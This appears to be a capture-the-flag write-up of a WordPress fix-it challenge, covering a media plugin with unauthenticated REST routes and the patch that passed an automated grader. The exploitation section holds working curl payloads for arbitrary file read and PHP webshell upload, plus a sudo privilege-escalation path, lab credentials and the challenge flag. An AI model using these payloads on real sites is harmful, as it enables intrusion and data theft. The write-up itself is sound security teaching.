# NewsFlash — unauthenticated WordPress REST file read, then hardening to pass the grader

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Turning the Tide |
| **Category** | Vulnerability Assessment (VA) |
| **Difficulty** | Expert · 340 pts |
| **Target** | `10.3.209.244` — Apache 2.4.52 / PHP 8.1 / WordPress + MySQL 8; SSH `:2222`; evaluator `:4000` |
| **Flag** | `FLAG{6ed8245c60ec4abb4fd2bf0821d45165}` |

**Print edition:** [`pdf/newsflash.pdf`](../pdf/newsflash.pdf)

## TL;DR

NewsFlash is a WordPress newsroom with a custom plugin, *NewsFlash Media Manager*
(`newsflash-media`), that registers four REST routes under `newsflash/v1`. Every route used
`'permission_callback' => '__return_true'`, and `read`/`delete` passed a client-supplied path
straight into `file_get_contents()` / `wp_delete_file()` with no confinement — unauthenticated
arbitrary file read and delete — while `upload` moved any uploaded file into the web-served uploads
directory with no extension check, giving RCE. The twist is the scoring: this is a fix-it challenge,
so a checker on TCP/4000 of the same host runs functionality and exploitation tests and only prints
the flag when the application is simultaneously functional *and* not exploitable.

## The brief

> *(The portal brief text was not captured in the engagement notes. The challenge is reconstructed
> below from the handed-out build and the live behaviour.)* NewsFlash is the Relay's captured
> WordPress newsroom. A custom media-management plugin exposes an unauthenticated REST surface that
> lets any caller read arbitrary files, delete arbitrary files, and upload arbitrary PHP into the
> webroot. The objective is not merely to prove the breach — it is a **fix-it** task: harden the
> plugin so the site keeps working while every one of those exploits stops working, and hold the
> application in that state until the automated evaluator releases the flag.

**Flag format:** `FLAG{32 hex characters}` (printed by the evaluator banner) · **Skills:** Web Exploitation / Vulnerability Assessment (Protection)

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.3.209.244` — Apache 2.4.52 (Ubuntu), SSH `:2222`, evaluator `:4000` |
| Service | WordPress (latest) + MySQL 8, custom plugin `newsflash-media` |
| Supplied artefacts | full build: `Dockerfile`, `wp-config.php`, Apache vhost, `init-wordpress.sh`, `sample-data/`, and the plugin source |
| Credentials | admin `admin:newsflash2024!`; DB `newsflash_user:newsflash_pass123`; access account `securecoder:securecoder99` |

The handout shipped the entire build, including the plugin source, which made this a "find and
prove the weakness, then fix it correctly" target rather than a reverse-engineering exercise. The
critical artefact was `init-wordpress.sh`, which seeds the admin and database credentials.

## Attack chain at a glance

```text
 [1] newsflash/v1 REST         all four routes: 'permission_callback' => '__return_true'
      │  read/delete feed a client path to file_get_contents() / wp_delete_file()
      ├─▶ POST …/media/read {"file_path":"/etc/passwd"}  →  file disclosure, no auth
      ▼
 [2] upload                    unchecked extension → .php into wp-content/uploads/
      ▼
 [3] www-data RCE              → securecoder:securecoder99 (sudo NOPASSWD: ALL) → root
      │  root finds NO flag file: this is a fix-it task
      ▼
 [4] Grader on TCP/4000        functionality: /, /media-manager/, media/list must stay 200
      │  exploitation: media/read|delete|upload unauthenticated must fail
      │  patched: can_manage_media() + safe_media_path() realpath confinement
      │  + a filename/extension allow-list on upload
      └─▶ [PASSED] Application is SECURE and functional!
          FLAG{6ed8245c60ec4abb4fd2bf0821d45165}
```

## Reconnaissance

1. Port scan.

```bash
$ nmap -Pn -p- --min-rate 2000 10.3.209.244
80/tcp    open  http          Apache httpd 2.4.52 (Ubuntu)
2222/tcp  open  ssh
4000/tcp  open  (NewsFlash Security Evaluation — plain TCP banner)
```

**Read:** the unusual third port is the evaluator. Its presence reframed the whole objective before
we even touched the app.

2. Locate the REST base. WordPress permalinks are `/index.php/%postname%/`, so the REST API lives
under `/index.php/wp-json/` (`/?rest_route=` also works):

```bash
$ curl -s http://10.3.209.244/index.php/wp-json/ | jq .namespaces
["oembed/1.0","wp/v2","wp-site-health/v1","wp-block-editor/v1","wp-abilities/v1","newsflash/v1"]
```

**Read:** `newsflash/v1` is the plugin's namespace, and it is advertised without authentication.

3. Read the plugin source from the handout. All four routes declare `'permission_callback' =>
'__return_true'`, and the handlers take client paths verbatim.

## The investigation

### Hypothesis 1 — the REST routes are trivially exploitable

The plugin code confirmed it immediately. `read_media_content` does
`file_get_contents($body['file_path'])` with no confinement, `delete` calls
`wp_delete_file($file_path)`, and `upload` does `move_uploaded_file($file['tmp_name'],
$upload_dir['path'].'/'.$file['name'])` with the original filename, no extension or MIME check, into
a web-served directory. A textbook arbitrary-read / arbitrary-delete / RCE trio. We reproduced it
live before touching anything so the write-up rests on observed behaviour, not on reading code.

### Hypothesis 2 — the flag is a file on disk

This was the hypothesis that died, and its death was the most important signal in the challenge. We
got a `www-data` shell from the upload, escalated to root through the deliberately weak image
(`securecoder` is in `sudo` with `(ALL) NOPASSWD: ALL`), and ran `grep -rIal "FLAG{" /` plus a scan
of `/root`. There was **no flag file anywhere** — only the Debian MySQL placeholder
`debian-5.7.flag`. That negative result meant the flag lives with the grader, not on the filesystem,
so the real target is "make the tests pass", not "find a file".

### Hypothesis 3 — the fix must match the evaluator's contract, not our instinct

The instinct after proving RCE was to lock the plugin down hard — but the challenge is graded by the
checker on `:4000`, so "secure" is whatever makes its tests pass. Tailing the access log while the
checker ran showed its four requests: `media/list`, `/`, `/media-manager/`, and `media/read`. The
functionality tests need the first three to keep answering; the security tests need `read` (and
`delete`/`upload`) to stop serving anonymous callers. A blanket lock of the `newsflash/v1` namespace
would have failed the functionality test, so the fix deliberately leaves `media/list` public and
tightens only the state-changing routes. Reading the checker's own request trace was the single
highest-value move of the whole engagement.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| `GET /wp-json/...` directly | Apache 404 | the permalink structure requires `/index.php/wp-json/` |
| `grep -rIal "FLAG{" /` and `/root` scan as root | nothing but `debian-5.7.flag` | the flag is not a file; it is held by the evaluator |
| Blanket-locking the whole `newsflash/v1` namespace | would 401 the evaluator's own `media/list` call | the fix must keep the public list endpoint answering, or the functionality test fails |
| Deleting our own test file and expecting it to stay gone | silently restored by `monitor_files.sh` (inotify + `uploads-backup`) | the image auto-restores files under `wp-content/uploads/`, which can look like a failed delete |
| `su` from the PHP-spawned shell | fails without a TTY | drive privilege change with a `pty.fork()` helper; `pexpect` is not installed |

The pattern: the challenge is not a normal capture-the-flag. Every dead end pointed the same way —
towards the evaluator's request trace as the actual specification of "secure".

## The breakthrough

Re-running the checker while tailing the Apache access log (`/var/log/apache2/newsflash_access.log`,
read as root) exposed exactly what the evaluator does, from `172.19.0.3` with
`python-requests/2.32.5`:

```text
GET  /index.php/wp-json/newsflash/v1/media/list     200   <- functionality: list must work
GET  /                                               200   <- homepage
GET  /index.php/media-manager/                       200   <- shortcode page renders
POST /index.php/wp-json/newsflash/v1/media/read      200   <- probe of a system file
```

So the contract is precise: the site must stay up, the Media Manager shortcode page must render, and
`read`/`delete`/`upload` must stop serving unauthenticated callers — while the public `list` endpoint
keeps answering. Reading the checker's own requests cost one `tail` and removed all guesswork. The access log was
itself only reachable because we already had root, which is a satisfying inversion: the exploit that
proved the vulnerability is the same foothold that let us read the grader's specification.

## Exploitation

Proving the finding first (before fixing it), with the exact payloads we later re-used as regression
tests:

```bash
# arbitrary read, unauthenticated
curl -s -X POST http://10.3.209.244/index.php/wp-json/newsflash/v1/media/read \
  -H 'Content-Type: application/json' -d '{"file_path":"/etc/passwd"}'
# {"success":true,...,"content":"cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaAp..."}   <- base64 of /etc/passwd

# unrestricted upload -> PHP webshell in the uploads dir
curl -s -F "media_file=@/tmp/pwn.php;filename=pwn.php" \
  http://10.3.209.244/index.php/wp-json/newsflash/v1/media/upload
# {"success":true,"file_path":"/var/www/html/newsflash/wp-content/uploads/2026/11/pwn.php"}

curl -s "http://10.3.209.244/wp-content/uploads/2026/11/pwn.php?c=id"
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

From that shell, root was reachable by design: `securecoder` (`securecoder:securecoder99`, the
published access account) is in `sudo` with `(ALL) NOPASSWD: ALL`. `/bin/su` needs a TTY, so we
drove it from a small `pty.fork()` helper and then `sudo -n`:

```bash
$ python3 /tmp/su.py 'sudo -n -l'
User securecoder may run the following commands on NewsFlash:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: ALL
```

Full root was confirmed (`id` → `uid=0`), and the file search for the flag came back empty — which
is what pointed us at the evaluator.

### The fix

We patched `wp-content/plugins/newsflash-media/newsflash-media.php` (backup kept at
`/root/newsflash-media.php.bak`):

1. **Authentication + capability on every state-changing route.** Replace
   `'permission_callback' => '__return_true'` with a `can_manage_media()` that returns
   `is_user_logged_in() && current_user_can('upload_files')`. `read`/`delete`/`upload` now answer
   `401 rest_forbidden` anonymously.
2. **Path confinement for read/delete.** A `safe_media_path()` helper rejects null bytes and stream
   wrappers (`scheme://`), resolves `realpath()` on both the uploads base and the requested file, and
   requires the canonical path to sit *inside* `wp_upload_dir()['basedir']` (prefix match with a
   trailing separator, so `uploads-evil/` cannot slip through).
3. **Upload hardening.** `sanitize_file_name(basename(...))`, an extension allow-list
   (`jpg,jpeg,png,gif,webp,pdf,doc,docx,txt,csv`), and `chmod 0644` after the move — a `.php` upload
   is now `403 File type not permitted`.
4. **Escape the admin UI.** `admin_page()` re-checks `current_user_can('manage_options')`, and the
   shortcode output escapes file names/paths (`esc_url_raw` on REST URLs, `$('<div>').text()` in JS)
   so a hostile filename cannot become XSS in the admin panel.
5. **`/media/list` stays public on purpose** — it only enumerates the uploads directory, and the
   evaluator's functionality test expects it to answer.

Verification from the outside, using the same payloads that had worked minutes earlier:

```bash
curl -s -X POST http://10.3.209.244/index.php/wp-json/newsflash/v1/media/read \
  -H 'Content-Type: application/json' -d '{"file_path":"/etc/passwd"}'
# {"code":"rest_forbidden","message":"Sorry, you are not allowed to do that.","data":{"status":401}}

curl -s -F "media_file=@/tmp/pwn.php;filename=pwn2.php" \
  http://10.3.209.244/index.php/wp-json/newsflash/v1/media/upload
# 401 rest_forbidden

curl -s http://10.3.209.244/index.php/wp-json/newsflash/v1/media/list
# {"success":true,"files":[...]}          <- functionality preserved
```

Re-running the evaluator:

```text
======== NewsFlash Security Evaluation ========
--- Running Functionality Tests ---
[+] Testing main application homepage...
[+] Testing Media Manager integration...
[SUCCESS] All core functionality is operational.

--- Running Security Exploitation Tests ---
[+] Testing unauthenticated access...
[+] Testing file read controls...
[+] Testing file deletion controls...
[+] Testing authenticated access...
[+] Testing file read controls...
[+] Testing file deletion controls...
[SUCCESS] All exploitation attempts failed.

================== RESULT ==================
[PASSED] Application is SECURE and functional!
Congratulations! You have successfully secured the application.
FLAG: FLAG{6ed8245c60ec4abb4fd2bf0821d45165}
==========================================
```

## Capturing the flag

```text
FLAG{6ed8245c60ec4abb4fd2bf0821d45165}
```

Validation: the value was printed by the evaluator's own banner only after it declared
`[PASSED] Application is SECURE and functional!`, and it matches the 32-hex shape the challenge
promised. There is no other copy of it anywhere in the image — we had already searched the whole
filesystem as root.

## Flags

| Flag | Source |
|---|---|
| `FLAG{6ed8245c60ec4abb4fd2bf0821d45165}` | Banner of the NewsFlash Security Evaluation service on `10.3.209.244:4000`, printed on `[PASSED]` |

## How we solved it — reasoning

- **The handout was the map.** The plugin source shipped verbatim with four `__return_true` routes
  taking raw client paths. We reproduced the finding live so the write-up rests on observed
  behaviour, then moved straight to proving impact.
- **Proving impact took a different route than the fix.** The arbitrary read and the webshell
  demonstrated the flaw; the empty flag search demonstrated where the flag actually is. A fix-it
  task's flag is held by the grader, so the target is "make the tests pass", not "find a file".
- **The evaluator's own requests were the specification.** Tailing the access log while the checker
  ran told us exactly which behaviour had to survive (homepage, shortcode page, public `list`) and
  which had to fail (anonymous read/delete/upload). That is why `list` stays public instead of
  blanket-locking the namespace.
- **Kept the fix minimal and verifiable.** Capability check for identity, `realpath()` prefix check
  for confinement, extension allow-list for uploads — each re-tested from outside with the same curl
  payloads that had worked before, so the "401 where it used to be 200" delta is the evidence.

The broadest lesson from this one is the difference between *exploiting* and *securing*. The exploit
phase took minutes because the handout shipped the vulnerable source verbatim; the hardening phase
took most of the engagement because the success criterion was external and precise. When a challenge
ships a checker on a second port, treat the checker's request trace as the challenge statement — it
turned "secure enough" from an opinion into a four-request contract.

## Traps and gotchas

- **REST lives under `/index.php/wp-json/`** (or `?rest_route=`); `/wp-json/` returns Apache 404
  because of the `/index.php/%postname%/` permalink structure.
- **SSH is on 2222, not 22.** The SSRF-able plugin runs on the same container as the app, so the
  webshell path is faster than SSH anyway.
- **`su` from a PHP-spawned shell needs a TTY** — drive it with `pty.fork()` + `select`, writing the
  password when the prompt appears (`pexpect` is not installed).
- **`monitor_files.sh` restores deleted uploads.** Deleting your own test file gets silently undone,
  which can look like a failed delete; it does not restore anything outside `wp-content/uploads/`.
- **Decoys:** `sample-data/admin-passwords.txt` and `sample-data/journalist-notes.txt` hold plausible
  but non-flag credentials; `db_backup.sql` and `server_config.txt` are one-line stubs.

## Defending against this

- Gate every REST route with a real capability check (`current_user_can('upload_files')` /
  `manage_options`), never `__return_true`.
- Confine all file operations with `realpath()` prefix checks against the uploads base, and reject
  null bytes and `scheme://` wrappers before any `file_get_contents`/`wp_delete_file`.
- Allow-list upload extensions and never trust the client filename; re-sanitise with
  `sanitize_file_name(basename(...))` and force non-executable permissions.
- Run WordPress with the minimum necessary filesystem permissions and a least-privilege service
  account, so a single plugin bug does not become `NOPASSWD` root.

## Appendix — IOC / evaluator request table

| Order | Request | Expected outcome after fix |
|---|---|---|
| 1 | `GET /index.php/wp-json/newsflash/v1/media/list` | 200 (functionality preserved) |
| 2 | `GET /` | 200 (homepage up) |
| 3 | `GET /index.php/media-manager/` | 200 (shortcode page renders) |
| 4 | `POST /index.php/wp-json/newsflash/v1/media/read` | 401 `rest_forbidden` (exploit blocked) |

## Tags

`wordpress`, `rest-api`, `permission_callback`, `arbitrary-file-read`, `arbitrary-file-delete`, `unrestricted-upload`, `rce`, `fix-it`, `grader`, `php`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(10.3.209.244), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
